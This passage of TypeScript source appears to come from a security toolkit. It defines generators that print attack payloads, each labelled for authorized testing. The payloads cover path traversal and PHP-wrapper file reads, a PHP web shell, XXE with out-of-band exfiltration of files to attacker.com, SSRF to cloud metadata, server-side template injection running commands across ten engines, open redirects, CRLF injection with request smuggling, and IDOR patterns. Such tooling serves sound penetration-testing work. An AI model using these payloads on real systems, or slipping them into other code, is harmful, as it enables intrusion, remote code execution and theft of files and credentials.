                output += `%uff0e%uff0e%u2215etc/passwd (fullwidth)\n`;
                output += `..%u2216..%u2216etc/passwd\n`;

                output += SEPARATOR;
                output += 'Path Truncation\n';
                output += SEPARATOR;
                output += `../../../etc/passwd....................[256+ chars]\n`;
                output += `../../../etc/passwd/./././././.[repeat]\n`;

                output += SEPARATOR;
                output += 'Filter Bypass\n';
                output += SEPARATOR;
                output += `....//....//....//etc/passwd\n`;
                output += `..../..../..../etc/passwd\n`;
                output += `....\\\\....\\\\....\\\\etc/passwd\n`;
                output += `..///////../////..////etc/passwd\n`;
                output += `..\\..\\.\\..\\..\\etc\\passwd\n`;

                output += SEPARATOR;
                output += 'PHP Wrappers\n';
                output += SEPARATOR;
                output += `php://filter/convert.base64-encode/resource=/etc/passwd\n`;
                output += `php://filter/read=string.rot13/resource=/etc/passwd\n`;
                output += `php://filter/convert.iconv.utf-8.utf-16/resource=/etc/passwd\n`;
                output += `php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd\n`;
                output += `php://input (POST: <?php system($_GET['c']); ?>)\n`;
                output += `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+\n`;
                output += `expect://id\n`;
                output += `phar://./archive.phar/file.txt\n`;
                output += `zip://archive.zip#file.txt\n\n`;
            }

            if (os === 'windows' || os === 'both') {
                output += SEPARATOR;
                output += 'Windows Target Files\n';
                output += SEPARATOR;
                windowsFiles.slice(0, 6).forEach(f => { output += `${winDots}${f}\n`; });

                output += SEPARATOR;
                output += 'Windows Encodings\n';
                output += SEPARATOR;
                output += `..\\..\\..\\windows\\win.ini\n`;
                output += `..%5c..%5c..%5cwindows%5cwin.ini\n`;
                output += `..%255c..%255c..%255cwindows%255cwin.ini\n`;
                output += `....\\\\....\\\\windows\\win.ini\n`;
                output += `file:///c:/windows/win.ini\n`;
                output += `\\\\?\\c:\\windows\\win.ini (UNC)\n\n`;
            }

            return output;
        }, { label: 'LFI Payloads' }),
    },

    // =================XXE PAYLOADS=================
    {
        primaryInput: 'file', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'xxe-payload-generator',
        name: 'XXE Payload Generator',
        description: 'XML External Entity injection payloads (for authorized testing)',
        category: 'security',
        keywords: ['xxe', 'xml', 'external', 'entity', 'injection', 'dtd', 'oob'],
        recipeCompatible: false,
        inputs: [
            { name: 'file', type: 'text', label: 'File to Read', placeholder: '/etc/passwd', defaultValue: '/etc/passwd' },
            { name: 'oobUrl', type: 'text', label: 'OOB Server URL (optional)', placeholder: 'http://attacker.com' },
        ],
        execute: async (inputs) => wrapTool(() => {
            const file = S(inputs.file) || '/etc/passwd';
            const oob = S(inputs.oobUrl);

            let output = 'XXE Payload Generator\n';

            output += SEPARATOR;
            output += 'Classic XXE (File Read)\n';
            output += SEPARATOR;
            output += `<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://${file}">]>\n<foo>&xxe;</foo>\n\n`;
            output += `<?xml version="1.0"?>\n<!DOCTYPE foo [<!ELEMENT foo ANY>\n<!ENTITY xxe SYSTEM "file://${file}">]>\n<foo>&xxe;</foo>\n\n`;

            output += SEPARATOR;
            output += 'PHP Wrappers\n';
            output += SEPARATOR;
            output += `<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=${file}">\n`;
            output += `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=${file}">\n`;
            output += `<!ENTITY xxe SYSTEM "expect://id">\n\n`;

            output += SEPARATOR;
            output += 'SSRF via XXE\n';
            output += SEPARATOR;
            output += `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">\n`;
            output += `<!ENTITY xxe SYSTEM "http://localhost:8080/admin">\n`;
            output += `<!ENTITY xxe SYSTEM "gopher://localhost:6379/_INFO">\n\n`;

            output += SEPARATOR;
            output += 'Blind XXE (Parameter Entities)\n';
            output += SEPARATOR;
            output += `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]>\n`;
            output += `<!DOCTYPE foo [<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">\n%eval;%exfil;]>\n\n`;

            if (oob) {
                output += SEPARATOR;
                output += 'OOB Data Exfiltration\n';
                output += SEPARATOR;
                output += `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "${oob}/xxe.dtd">%xxe;]>\n\n`;
                output += '# Save as xxe.dtd on your server:\n';
                output += `<!ENTITY % file SYSTEM "file://${file}">\n`;
                output += `<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM '${oob}/?data=%file;'>">\n`;
                output += '%eval;\n%exfiltrate;\n\n';
            }

            output += SEPARATOR;
            output += 'Error-Based XXE\n';
            output += SEPARATOR;
            output += `<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">\n%eval;%error;\n\n`;

            output += SEPARATOR;
            output += 'XInclude Attack\n';
            output += SEPARATOR;
            output += `<foo xmlns:xi="http://www.w3.org/2001/XInclude">\n<xi:include parse="text" href="file://${file}"/></foo>\n\n`;

            output += SEPARATOR;
            output += 'SVG XXE\n';
            output += SEPARATOR;
            output += `<?xml version="1.0"?>\n<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file://${file}">]>\n<svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>\n`;

            return output;
        }, { label: 'XXE Payloads' }),
    },

    // =================SSTI PAYLOADS=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'ssti-payload-generator',
        name: 'SSTI Payload Generator',
        description: 'Server-Side Template Injection payloads (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['ssti', 'template', 'injection', 'jinja', 'twig', 'freemarker'],
        inputs: [
            {
                name: 'engine',
                type: 'select',
                label: 'Template Engine',
                defaultValue: 'all',
                options: [
                    { label: 'All Engines', value: 'all' },
                    { label: 'Jinja2 (Python)', value: 'jinja2' },
                    { label: 'Twig (PHP)', value: 'twig' },
                    { label: 'Freemarker (Java)', value: 'freemarker' },
                    { label: 'Velocity (Java)', value: 'velocity' },
                    { label: 'Smarty (PHP)', value: 'smarty' },
                    { label: 'Mako (Python)', value: 'mako' },
                    { label: 'ERB (Ruby)', value: 'erb' },
                    { label: 'Pebble (Java)', value: 'pebble' },
                    { label: 'Jade/Pug (Node)', value: 'jade' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const engine = S(inputs.engine, 'all');

            const payloads: Record<string, string[]> = {
                'jinja2': [
                    '{{7*7}}',
                    '{{7*\'7\'}}',
                    '{{config}}',
                    '{{config.items()}}',
                    '{{self.__dict__}}',
                    '{{request.environ}}',
                    '{{request.application.__globals__}}',
                    "{{''.__class__}}",
                    "{{''.__class__.__mro__}}",
                    "{{''.__class__.__mro__[1].__subclasses__()}}",
                    "{{''.__class__.__base__.__subclasses__()}}",
                    "{{request.application.__globals__.__builtins__}}",
                    "{{cycler.__init__.__globals__.os.popen('id').read()}}",
                    "{{joiner.__init__.__globals__.os.popen('id').read()}}",
                    "{{namespace.__init__.__globals__.os.popen('id').read()}}",
                    "{{lipsum.__globals__.os.popen('id').read()}}",
                    "{{lipsum.__globals__.__builtins__['__import__']('os').popen('id').read()}}",
                    "{%for x in ().__class__.__base__.__subclasses__()%}{%if x.__name__=='catch_warnings'%}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{%endif%}{%endfor%}",
                ],
                'twig': [
                    '{{7*7}}',
                    '{{7*\'7\'}}',
                    '{{dump(app)}}',
                    '{{app.request.server.all|join(\',\')}}',
                    '{{_self}}',
                    '{{_self.env}}',
                    '{{_self.env.display("id")}}',
                    '{{["id"]|filter("system")}}',
                    '{{["id"]|map("system")|join}}',
                    '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}',
                    '{{_self.env.setCache("ftp://attacker.com/")}}{{_self.env.loadTemplate("backdoor")}}',
                    "{{'/etc/passwd'|file_excerpt(1,30)}}",
                ],
                'freemarker': [
                    '${7*7}',
                    '${7*"7"}',
                    '${.version}',
                    '${.data_model}',
                    '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
                    '<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>${ob("java.lang.ProcessBuilder","id").start()}',
                    '[#assign ex="freemarker.template.utility.Execute"?new()]${ex("id")}',
                    '${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve(\'/etc/passwd\').toURL().openStream().readAllBytes()?join(\" \")}',
                    '<#list .data_model as key, value>${key}=${value}</#list>',
                ],
                'velocity': [
                    '#set($x=7*7)${x}',
                    '$class.inspect("java.lang.Runtime")',
                    '$class.inspect("java.lang.Runtime").type',
                    '$class.inspect("java.lang.Runtime").type.getRuntime()',
                    '$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")',
                    '#set($rt=$class.inspect("java.lang.Runtime").type.getRuntime())#set($proc=$rt.exec("id"))#set($out=$proc.getInputStream())#foreach($i in [1..$out.available()])$chr.toChars($out.read())#end',
                    '#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")',
                ],
                'smarty': [
                    '{php}echo 7*7;{/php}',
                    '{math equation="7*7"}',
                    '{self::getStreamVariable("file:///etc/passwd")}',
                    '{Smarty_Internal_Write_File::writeFile("/tmp/pwned","test",self::clearConfig())}',
                    '{system("id")}',
                    '{if system("id")}{/if}',
                    '{fetch file="/etc/passwd"}',
                    '{include file="/etc/passwd"}',
                ],
                'mako': [
                    '${7*7}',
                    '<%import os%>${os.popen("id").read()}',
                    '${self.module.cache.util.os.popen("id").read()}',
                ],
                'erb': [
                    '<%= 7*7 %>',
                    '<%= system("id") %>',
                    '<%= `id` %>',
                    '<%= IO.popen("id").readlines() %>',
                    '<%= require "open3"; Open3.capture2("id") %>',
                ],
                'pebble': [
                    '{{7*7}}',
                    '{{ variable.getClass().forName("java.lang.Runtime").getRuntime().exec("id") }}',
                ],
                'jade': [
                    '#{7*7}',
                    '-var x = root.process.mainModule.require("child_process").execSync("id").toString()',
                ],
            };

            let output = 'SSTI Payload Generator\n';
            output += 'Detection: {{7*7}} or ${7*7} → should return 49\n';

            const addEngine = (name: string, list: string[]) => {
                output += SEPARATOR;
                output += `${name}\n`;
                output += SEPARATOR;
                list.forEach((p, i) => { output += `${i + 1}. ${p}\n`; });
                output += '\n';
            };

            if (engine === 'all') {
                Object.entries(payloads).forEach(([name, list]) => addEngine(name.toUpperCase(), list));
            } else {
                addEngine(engine.toUpperCase(), payloads[engine] || []);
            }

            return output;
        }, { label: 'SSTI Payloads' }),
    },

    // =================OPEN REDIRECT=================
    {
        primaryInput: 'target', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'open-redirect-cheatsheet',
        name: 'Open Redirect Cheatsheet',
        description: 'URL redirect bypass payloads (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['redirect', 'open', 'url', 'bypass', 'ssrf'],
        informational: true,
        inputs: [
            { name: 'target', type: 'text', label: 'Redirect Target', placeholder: 'https://evil.com', defaultValue: 'https://evil.com' },
        ],
        execute: async (inputs) => wrapTool(() => {
            const target = S(inputs.target) || 'https://evil.com';

            let output = 'Open Redirect Cheatsheet\n';

            output += SEPARATOR;
            output += 'Bypass Payloads\n';
            output += SEPARATOR;
            output += `//evil.com\n`;
            output += `\\/\\/evil.com\n`;
            output += `/\\evil.com\n`;
            output += `//evil.com/%2f..\n`;
            output += `https:evil.com\n`;
            output += `http://legit.com@evil.com\n`;
            output += `http://evil.com#legit.com\n`;
            output += `http://evil.com?legit.com\n`;
            output += `${target.replace('https://', '%68%74%74%70%73%3a%2f%2f')}\n\n`;

            output += 'Test with: ?url=, ?redirect=, ?next=, ?return=\n';

            return output;
        }, { label: 'Open Redirect' }),
    },

    // =================CRLF INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'crlf-injection-cheatsheet',
        name: 'CRLF Injection Cheatsheet',
        description: 'Carriage Return Line Feed injection payloads (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['crlf', 'header', 'injection', 'http', 'response', 'splitting'],
        informational: true,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Payload Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Basic Payloads', value: 'basic' },
                    { label: 'Header Injection', value: 'headers' },
                    { label: 'Response Splitting', value: 'splitting' },
                    { label: 'Encoded Variations', value: 'encoded' },
                    { label: 'Request Smuggling', value: 'smuggling' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections = {
                'basic': {
                    title: 'Basic CRLF Payloads',
                    items: [
                        '%0d%0a',
                        '%0a',
                        '%0d',
                        '%0d%0a%0d%0a',
                        '%0d%0a%09',
                        '\\r\\n',
                        '\\r',
                        '\\n',
                    ]
                },
                'headers': {
                    title: 'Header Injection',
                    items: [
                        '%0d%0aSet-Cookie:crlf=injection',
                        '%0d%0aSet-Cookie:session=attacker%0d%0a',
                        '%0d%0aX-Injected-Header:value',
                        '%0d%0aLocation:https://evil.com',
                        '%0d%0aContent-Type:text/html',
                        '%0d%0aContent-Length:0',
                        '%0d%0aX-XSS-Protection:0',
                        '%0d%0aAccess-Control-Allow-Origin:*',
                    ]
                },
                'splitting': {
                    title: 'Response Splitting (XSS via CRLF)',
                    items: [
                        '%0d%0a%0d%0a<html><script>alert(1)</script></html>',
                        '%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(1)</script>',
                        '%0d%0aContent-Length:35%0d%0a%0d%0a<html>Injected</html>',
                    ]
                },
                'encoded': {
                    title: 'Encoded Variations',
                    items: [
                        '%E5%98%8A%E5%98%8D (UTF-8 encoded)',
                        '%c0%8d%c0%8a (Overlong UTF-8)',
                        '%%0d%%0a (Double URL encode)',
                        '%250d%250a (Double URL encode v2)',
                        '%25%30%64%25%30%61 (Triple encode)',
                        '%u000d%u000a (Unicode)',
                    ]
                },
                'smuggling': {
                    title: 'HTTP Request Smuggling via CRLF',
                    items: [
                        'GET / HTTP/1.1%0d%0aHost: attacker.com%0d%0a%0d%0aGET /admin HTTP/1.1',
                    ]
                }
            };

            let output = 'CRLF Injection Cheatsheet\n';

            const addSection = (key: string) => {
                const section = sections[key as keyof typeof sections];
                if (section) {
                    output += SEPARATOR;
                    output += `${section.title}\n`;
                    output += SEPARATOR;
                    section.items.forEach(item => { output += `${item}\n`; });
                    output += '\n';
                }
            };

            if (category === 'all') {
                Object.keys(sections).forEach(key => addSection(key));
            } else {
                addSection(category);
            }

            output += 'Test Parameters\n';
            output += '• ?url=, ?redirect=, ?next=, ?return=\n';
            output += '• Host header, X-Forwarded-For, Referer\n';
            output += '• User-Agent, Cookie values\n';
            output += '• Any header that gets reflected\n';

            return output;
        }, { label: 'CRLF Injection' }),
    },



    // =================IDOR CHEATSHEET=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'idor-cheatsheet',
        name: 'IDOR/Access Control Cheatsheet',
        description: 'IDOR and broken access control test patterns (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['idor', 'access', 'control', 'bac', 'authorization', 'id', 'uuid'],
        informational: true,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Attack Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Numeric ID Manipulation', value: 'numeric' },
                    { label: 'Encoded/Hashed IDs', value: 'encoded' },
                    { label: 'Parameter Pollution', value: 'pollution' },
                    { label: 'HTTP Method Tampering', value: 'http' },
                    { label: 'Path Traversal IDs', value: 'path' },
                    { label: 'Header Bypasses', value: 'headers' },
                    { label: 'GraphQL IDOR', value: 'graphql' },
                    { label: 'Vulnerable Parameters', value: 'params' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections = {
                'numeric': {
                    title: 'Numeric ID Manipulation',
                    items: [
                        '/api/user/123 → /api/user/124 (increment)',
                        '/api/user/123 → /api/user/122 (decrement)',
                        '/api/user/123 → /api/user/1 (first user)',
                        '/api/user/123 → /api/user/0 (zero)',
                        '/api/user/123 → /api/user/-1 (negative)',
                        '/api/user/123 → /api/user/999999 (high number)',
                        '/api/user/123 → /api/user/00123 (zero-padded)',
                        '/api/user/123 → /api/user/123.0 (float)',
                    ]
                },
                'encoded': {
                    title: 'Encoded/Hashed ID Attacks',
                    items: [
                        'Base64: MTIz → decode to 123, change, re-encode',
                        'Hex: 0x7B → decode, modify, re-encode',
                        'MD5: Enumerate md5(1), md5(2), md5(3)...',
                        'UUID v1: Extract timestamp, generate nearby UUIDs',
                        'JWT: Decode payload, modify user_id, re-sign',
                        'Encrypted IDs: Check for ECB mode patterns',
                    ]
                },
                'pollution': {
                    title: 'Parameter Pollution',
                    items: [
                        '?user_id=123&user_id=456 (duplicate param)',
                        '?user_id[]=123&user_id[]=456 (array)',
                        '?user_id=123,456 (comma separated)',
                        'POST: user_id=123 + GET: ?user_id=456',
                        'JSON: {"user_id":123,"user_id":456}',
                    ]
                },
                'http': {
                    title: 'HTTP Method Tampering',
                    items: [
                        'GET /admin → POST /admin',
                        'GET /admin → PUT /admin',
                        'GET /admin → DELETE /admin',
                        'GET /admin → PATCH /admin',
                        'X-HTTP-Method-Override: PUT',
                        'X-Method-Override: DELETE',
                        '_method=PUT (form parameter)',
                    ]
                },
                'path': {
                    title: 'Path Traversal in IDs',
                    items: [
                        '/api/user/123/../456',
                        '/api/user/123%2f..%2f456',
                        '/api/user/123;id=456',
                        '/api/v1/user/123 → /api/v2/user/123',
                    ]
                },
                'headers': {
                    title: 'Header-Based Bypasses',
                    items: [
                        'X-Original-URL: /admin',
                        'X-Rewrite-URL: /admin',
                        'X-Forwarded-For: 127.0.0.1',
                        'X-Remote-IP: 127.0.0.1',
                        'X-Client-IP: 127.0.0.1',
                        'X-Real-IP: 127.0.0.1',
                        'Referer: https://admin.target.com',
                    ]
                },
                'graphql': {
                    title: 'GraphQL IDOR',
                    items: [
                        'query { user(id: 123) { ... } } → id: 124',
                        'Introspection → find hidden queries',
                        'Batching: [{query1},{query2}]',
                        'Aliases: { a: user(id:1) b: user(id:2) }',
                    ]
                },
                'params': {
                    title: 'Common Vulnerable Params',
                    items: [
                        'id, user_id, account_id, doc_id, order_id',
                        'file, filename, path, report, invoice',
                        'email, username, uid, guid, pid',
                    ]
                }
            };

            let output = 'IDOR/Broken Access Control Cheatsheet\n';

            const addSection = (key: string) => {
                const section = sections[key as keyof typeof sections];
                if (section) {
                    output += SEPARATOR;
                    output += `${section.title}\n`;
                    output += SEPARATOR;
                    section.items.forEach(item => { output += `${item}\n`; });
                    output += '\n';
                }
            };

            if (category === 'all') {
                Object.keys(sections).forEach(key => addSection(key));
            } else {
                addSection(category);
            }

            return output;
        }, { label: 'IDOR Cheatsheet' }),
    },
];
